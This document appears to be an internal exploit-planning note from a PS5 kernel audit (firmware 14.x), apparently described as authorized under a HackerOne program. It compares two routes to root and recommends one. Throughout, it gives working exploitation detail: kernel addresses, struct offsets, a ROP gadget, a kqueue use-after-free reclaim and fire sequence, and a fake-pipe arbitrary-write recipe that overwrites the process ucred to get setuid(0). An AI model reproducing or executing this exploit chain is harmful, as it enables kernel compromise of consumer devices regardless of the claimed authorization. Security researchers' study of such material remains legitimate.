# finding-read-unlock-path — EXACT path to root once the FloodWrite addressable READ works

2026-12-16. Authorized Sony HackerOne kernel audit (PS5 14.00). Static read-only on `14.22/kernel.elf`
(base `0xffffffff80210000`, `.text` delta 0 vs 14.00). `running = static + SLIDE`. No console, no probe
edits — the parent drives the console. Per CLAUDE.md everything is dumped from the live console; every
absolute RVA here is a 14.22 value, **re-anchor it against a same-boot F12 leak before any slide-dependent
act** (`finding-kaslr-slide.md`).

**Scope / assumption.** We now have: (1) addressable kernel READ = `pipe_read` copyout of N bytes from any
`CHOSEN_VA` (survival-safe, `finding-pipe-arb-primitive.md`, `finding-pipe-wake-isolation.md`); (2) the
fixed-source F12 slide leak **and** its socket* leak (`finding-f12-ucred-bridge.md`); (3) imperative
`native_call` (read-decide-write round trips). Question: lay out the exact loop to root for **Route A**
(F7 0-panic cap-62) and **Route B** (FloodWrite full R/W), recover `ucred_kva` for both, and recommend.

---

## VERDICT

> **Take Route B (FloodWrite full R/W).** Confidence: HIGH.
> The addressable READ *is* the FloodWrite carrier (pipe-park + GPU-corrupt + EOF-wake). Once it works,
> the arbitrary WRITE is the **same carrier with `pipe_read`→`pipe_write` and one extra frame-offset pin** —
> no new kernel bug, no CFI, no reclaim lottery. Root = one `ucred` read-modify-write via the so-bridge.
> **Route A is strictly dominated:** the READ only unblocks F7's *self-verify gate*; F7 still needs a
> **second, still-unlanded** primitive (the dce 256-zone RTHDR reclaim from WebKit — the contention wall of
> `finding7-status`/`finding-s1-cap62-attack.md`) and re-incurs the heavy-RTHDR-spray WebProcess OOM. Route A
> gives nothing Route B's arbitrary write lacks, and its write-what-where target set is identical.

Distance-to-root × reliability: **B ≫ A.** Keep A only as an independent second-confirmation of a cap-62
oracle if Route B's write ever needs cross-checking.

---

## 0. THE SHARED KEYSTONE — `ucred_kva` recovery (identical for A and B, one addressable read)

This is the single recovery both routes need, and the addressable read makes it trivial — **no TD walk, no
`curthread` leak, no second fire.** It supersedes BOTH the old F12 2-fire bridge (`finding-f12-ucred-bridge.md`
§fire-1) AND the FloodWrite plan's `read64(TD+0x140)` walk (`finding-floodwrite-implplan.md` §4.2, whose
`TD_kva` was itself an open gap).

**Evidence chain (all verified):**
- F12 fixed-source over-read leaks `so` = **our own PF_ROUTE `struct socket*`** at the echoed
  `author+0x98 == author+0xa0` (route_output's saved `r13==r14`; `finding-f12-ucred-bridge.md`
  "What F12 actually leaks", `finding-ucred-va-leak.md` Approach 3). This leak exists **today**, fixed-source.
- `so_cred @ socket+0x318`: `sonewconn 0x80710770` does `*(u64*)(so+0x318)=crhold(parent->so_cred)`;
  `socreate` sets `so_cred=crhold(td->td_ucred)`. So our socket's `so_cred` **is our process's `p_ucred`**.
- All WebProcess threads share `proc->p_ucred` (`proc+0x40=p_ucred`, `zzb-ucred-recipe.md`;
  `td_ucred=td+0x140` aliases it, `finding-cap62-body-validate.md` §1b). Patching this one `ucred` elevates
  the whole process.

**Recipe (one addressable read off an already-leaked value):**
```
so_kva  = leaked author+0x98            ; F12, per-boot const, keep the PF_ROUTE fd open
ucred   = read64(so_kva + 0x318)        ; <-- the ONE addressable read that recovers ucred_kva
```
**Sanity-gate before any write (cheap, all addressable reads):**
```
assert read64(ucred + 0x58) == 0x480100000000002c      ; authid class (finding-cap62-body-validate §1d)
old = read64(ucred + 0x60)                              ; current cap[0]; baseline (sc587) = 0x2000… (cap-61)
assert read32(ucred + 0x00) is small & non-zero         ; cr_ref sane (not a wild pointer)
```
A failing gate ⇒ `so_kva` stale / wrong read ⇒ abort before touching kernel memory (no fault risk).

> **This block is reused verbatim by both routes below.** It is the reason neither route needs a numeric-VA
> linchpin, DMEM, or cross-cache (`finding-f12-ucred-bridge.md` Net).

---

## 1. ROUTE A — F7 0-panic cap-62 (what the read unblocks, and what it does NOT)

### 1.1 What the read actually unblocks
`finding-f7-groom-verify.md §5` is explicit: F7's reads **#2–#10** (zone256 ptr, `R.floor/cnt/entries`,
`L.cnt`, `O_kva`, and the `*(O_kva+0x38)==WRITE_SLOT+SLIDE` verify gate #10) were **all unavailable** because
fixed-source F12 cannot aim at a chosen VA. The addressable READ makes **every one of them** executable.
This turns the ~50 % fire-on-foreign-content panic into the designed **0 %-panic verify-before-fire** loop.

### 1.2 The exact loop (per groom attempt)
```
1. PIN      cpuset_setaffinity(core 9)                              ; WebProcess cpuset {9,11,13,14,15}
2. SLIDE    SLIDE = F12_leak(author+0xa8) − 0x83b5c310 ; validate   ; refuse (return) on any mismatch
3. ZONE     zone256 = read64( kmemzones+voff + kmemsize[0x98]*48 + sub*8 ) + SLIDE   ; or read a live
            256-obj slab backptr.  R_ptr = zone256+0x180+9*0x40 ; L_ptr likewise
4. GATE     assert read16(L_ptr+0x10)==0 ; draws = read16(R_ptr+0x00? cnt) − read16(R_ptr+0x04 floor)
5. FREE O   EV_ADD(ident=(6<<48)|1, DCE_FILTER=0xfff3) → f_attach → O alloc, kn+0x10=O+0x30
            close(dce_fd) → dtor 0x808a1ec0 → free(O, M_dce, 0x98) to the 256 zone (unlinks pid-list first)
6. DRAIN+SPRAY  drain L→0 ; spray K=draws controlled 152-B RTHDR arms:
            arm plants  O+0x38=WRITE_SLOT+SLIDE(0x804699e0) , O+0x58=&arm(userland) , O+0x40=BENIGN(0x80469320)
7. O_kva    walk kqueue fd→f_data→kq_knhash[hash(ident)]→knote(kn_id,kn_filter==0xfff3) ; O_kva=read64(kn+0x10)−0x30
8. VERIFY   if read64(O_kva+0x38) == WRITE_SLOT+SLIDE  → LANDED → go 9 ;  else DON'T FIRE, retry (new load)
9. ARM RMW  (uses §0) ucred=read64(so_kva+0x318) ; new = read64(ucred+0x60) | 0x4000000000000000
            arm[0]=ucred+0x50  (DEST=+0x10 ⇒ ucred+0x60) ; arm[0x18]=&arm ; arm[0x88]=new ; O+0x58=&arm
10. FIRE    re-EV_ADD same (ident,filter) → kqueue_register modify @0x8051b32c:
            rbx=*(O+0x38)=WRITE_SLOT ; rdi=*(O+0x58)=&arm ; call rbx → gadget 0x806377a0:
            *( *(arm)+0x10 ) = *( *(arm+0x18)+0x88 )  ⇒  *(ucred+0x60) = new
11. ORACLE  sc587(pid=0,&buf136) : buf[1] flips 0x2000… → 0x6000… ⇒ cap-62 SET
```
Gadget semantics (`finding-f7-firewrite.md §1`): `rcx=*(rdi+0x18); rax=*(rdi); rcx=*(rcx+0x88); *(rax+0x10)=rcx`,
`rdi=kl_lockarg`, SMAP-off ⇒ kernel derefs our userland arm. One kernel write (`ucred+0x60`); every kernel
read the gadget needs is on the userland arm. Verify-gate #8 gates the `EV_ADD` ⇒ a miss issues **no kernel
call** ⇒ no CFI check ⇒ no panic (`finding-f7-firewrite.md §4`). Teardown-safe: `O+0x40=BENIGN 0x80469320`
(`void(void*)` no-op `0x8051c9b0`).

### 1.3 Fire / step count (Route A)
- **Fires to root: 1.** cap-62 is the master gate → `sc573` (mdbg) arbitrary kernel R/W; finish uid=0 /
  authid / prison via `sc573`, **no further F7 fires** (`finding-f12-ucred-bridge.md` Net "cap-62 → sc573
  arbitrary R/W"; fork/vfork/setuid EPERM are the cap-62 gate itself, `finding-nativecall-reopens.md`).
- **Addressable reads per attempt: ~10** (slide via F12, zone/R/L ×4, O_kva walk ×3, verify ×1, ucred ×1,
  old-caps ×1) — each read #7–#10/#ucred is **itself a full FloodWrite read cycle**.
- **Attempts until land ≈ `R.cnt/(R.cnt−floor)`** (secure-UMA random draw; `finding-uma-randomized-reclaim.md`),
  but every miss is now **crash-free** (verify-gate), so throughput = loads/HIT with **zero** Pi cold-boots.

### 1.4 Route A's unmoved wall (why the read is not enough)
The read unblocks **verification**, not **landing**. F7 still must land the **dce 256-zone RTHDR reclaim from
WebKit** — the contention wall (`finding7-status`, `finding-s1-cap62-attack.md`), which `native_call`
re-opens only as *timing* (`finding-nativecall-reopens.md §1`), not as density — **and** step 6's `K`-arm
RTHDR spray is a known **WebProcess-OOM** contributor (`finding-f7-groom-verify.md §5` caveat, the project
blocker). So Route A = FloodWrite-read-infra **plus** a second, still-probabilistic primitive, stacked.

---

## 2. ROUTE B — FloodWrite full R/W → root (the read is done; add the mirror WRITE)

Once the READ works, **all** FloodWrite infrastructure is live (pipe-park, GPU plant+corrupt, EOF-wake,
locator B that recovers `pageBase`, the parked `rpipe`, and `PIPE_MTX` off the frame). The WRITE is the exact
mirror against `pipe_write` (`finding-pipe-arb-primitive.md §2`, `finding-floodwrite-implplan.md §4`).

### 2.1 The write-park offset pinning (the ONE new thing vs. the read)
`pipe_read` does `sub rsp,0x28` ⇒ `_sleep`'s pushed caller-`rbx` (the `rpipe` controlling cell) lands at
frame **`0x36a8`**. `pipe_write` parks in a **different `_sleep` call-site** with `sub rsp,0x38` ⇒ the pushed
`wpipe` cell sits **0x10 deeper**, at a **different absolute frame offset** — it is **not** `0x36a8` and must
be pinned separately (`finding-pipe-arb-primitive.md §4 "Write-park note"`):
- **Rule:** `write_cell = R0 − 0x30`, where `R0` = `pipe_write`'s `msleep` rsp (same `R0−0x30` geometry,
  measured off the write site, not the read site).
- **Self-validating locate (no blind offset):** GPU-scan the write-park frame; the correct `write_cell` is the
  qword holding `wpipe`. For the **write end** `wpipe = pair+0x108` ⇒ `[wpipe+0xe8] = pair = wpipe−0x108`.
  Confirm by reading `[write_cell+0xe8]` from the frame and checking it equals `[write_cell]−0x108`.
- **Mutex plant:** set `fake+0xe8 = [write_cell] − 0x108` (= real `pipepair` base). The write path is **more
  tolerant** than the read: `pipe_write` takes its lock from the saved stack local `[rbp−0x30]`, **not** from
  `[rbx+0xe8]` (`finding-floodwrite-implplan.md §0`, `finding-pipe-arb-primitive.md §2`), so corrupting `rbx`
  cannot desync the write lock — `fake+0xe8` is parity only. Read the write-path `msleep` flags/wmesg word live
  off a known-good write-park frame once (differs from read's `0x104c`/"piperd").

### 2.2 The fake `wpipe` (write N bytes to kernel `DEST`)
```
cnt=+0x00=0 ; in=+0x04=0 ; out=+0x08=0 ; size=+0x0c=0x4000 ; buffer=+0x10=DEST ; +0xe8=[write_cell]−0x108 ; +0xf0=0 ; +0xf4=1
```
Wake: pre-fill a 2nd pipe so the child `write(wfd2,src,n)` blocks in `pipe_write`; then **drain** it —
`read(rfd2,scratch,0x4000)` (or `close(rfd2)`) gives the writer room → on re-read `rbx=fakeKVA2`,
`uiomove(DEST+in, len, uio)` **copyin** of our `write()` bytes to `DEST` (`pipe_write 0x80a10b24..0x80a10b31`).
Thread returns to userland cleanly (saved `[rbp−0x30]` lock, no RIP/CFI) — survival-safe.

### 2.3 Root sequence (reads via §0/Step-3 read primitive; writes via §2.1–2.2)
```
1. ucred = read64(so_kva + 0x318)                       ; §0 keystone
2. GATE  authid==0x480100000000002c ; cr_ref sane       ; §0 sanity (abort on miss)
3. RMW   old = read64(ucred+0x60) ; build the ZZB cred block in userland:
            +0x04 cr_uid=0 ; +0x08 cr_ruid=0 ; +0x30 cr_prison=&prison0(0x82e36fe0+SLIDE) ;
            +0x58 authid=0x480100000000002c(keep) ; +0x60 = old | 0x4000000000000000 (or 0xFFFF…FFFF all-caps) ;
            +0x68 cap[1]=0xFFFF…FFFF
4. WRITE one contiguous copyin, buffer=ucred+0x04, N=0x64  → patches +0x04..+0x68 in one wake
            (or split into per-field writes; each is one write-park cycle)
5. VERIFY (addressable read) read32(ucred+0x04)==0 && (read64(ucred+0x60)>>62)&1==1
6. ROOT  native_syscall(setuid,[0]) ; getuid()==0  ⇒ ROOTED
7. (opt) fd_rdir real-root: proc=read64(TD+0x8→proc) ; fd=read64(proc+p_fd) ; WRITE *(fd+0x10)=rootvnode
```
Minimal root = **1 wide `ucred` write** (step 4) + ~3 reads (ucred recover, caps readback, verify). No F7
groom, no dce RTHDR reclaim, no kqueue, no CFI, no OOM-heavy spray — and it reuses the **exact** carrier that
already produced the READ, swapping only `pipe_read`→`pipe_write`.

### 2.4 Fire / step count (Route B)
- **Write "fires": 1** (the `ucred` copyin), optionally +1 for `fd_rdir`. Each is a drain/close-wake, not a
  fire-on-content lottery.
- **Reads: ~3–4.** All survival-safe.
- **New engineering vs. the working READ: one** (the §2.1 write-frame pin, self-validating).

---

## 3. A vs. B — recommendation

| axis | Route A (F7 cap-62) | Route B (FloodWrite R/W) |
|---|---|---|
| new primitive needed after READ | **YES** — land dce 256-zone RTHDR reclaim from WebKit (**unsolved** contention wall) | **NO** — mirror the live carrier to `pipe_write` |
| new code | zone/R/L recon + O_kva walk + verify + RTHDR spray + CFI fire chain | one write-frame-offset pin (self-validating) |
| WebProcess OOM exposure | **HIGH** — heavy `K`-arm RTHDR spray (the project blocker) | **LOW** — one extra lean pipe-park (2nd pipe) |
| panic surface | 0 % *if* verify lands, but relies on CFI-valid fire | none — no RIP/CFI, write lock uses `[rbp−0x30]`, isolation proven |
| landing model | probabilistic (secure-UMA draw) | deterministic (GPU-corrupt the located cell) |
| writes-to-root | 1 fire → `sc573` | 1 copyin → `setuid(0)` |
| ucred recovery | §0 so-bridge (shared) | §0 so-bridge (shared) |

**Recommend Route B.** It is **closer to root** (reuses 100 % of the proven READ carrier; the WRITE is one
self-validating edit away) **and more reliable** (deterministic landing, no CFI, survival-safe by
construction, isolation proven, and lighter on the JS heap that is OOM-ing today). Route A's only unique
asset — arbitrary write-what-where — is exactly what Route B's `pipe_write` copyin already is, over the same
`ucred` target set, so Route A adds a second unsolved reclaim wall for zero marginal capability. Treat Route A
as a fallback oracle, not the primary.

---

## Caveats
- All RVAs are 14.22; **re-anchor every absolute against a same-boot F12 leak** before use
  (`finding-kaslr-slide.md`; 14.22→14.00 class/shift unproven, `finding-15-bt-knlist-uaf.md` PIVOT).
- Route B hard gate: `fake+0xe8` parity + the write-frame pin — self-validated by `[write_cell+0xe8]==
  [write_cell]−0x108` and the live msleep-flags readback; a wrong write_cell = a missed copyin (NOFRAME guard
  keeps it panic-free), not a corruption.
- `ucred` sanity-gate (§0) is mandatory before any write: a stale `so_kva` would otherwise aim a copyin at a
  wild VA.
- The project's current blocker (PCBLAND WebProcess OOM) is orthogonal to this plan and favours B: B adds only
  one lean pipe-park, A re-adds the heavy RTHDR spray.

## Next step
Wire the Route B WRITE: apply `finding-floodwrite-implplan.md` STEP 1 (gc fd fix) + run the PCBWRITE sentinel
(`DST[0x1000]==0xcafebabedeadbeef`) to prove the GPU-write lane; then add the `pipe_write` park with the §2.1
self-validating frame pin, do the §0 `ucred=read64(so_kva+0x318)` recovery, and fire the one §2.3 copyin to
`setuid(0)`.
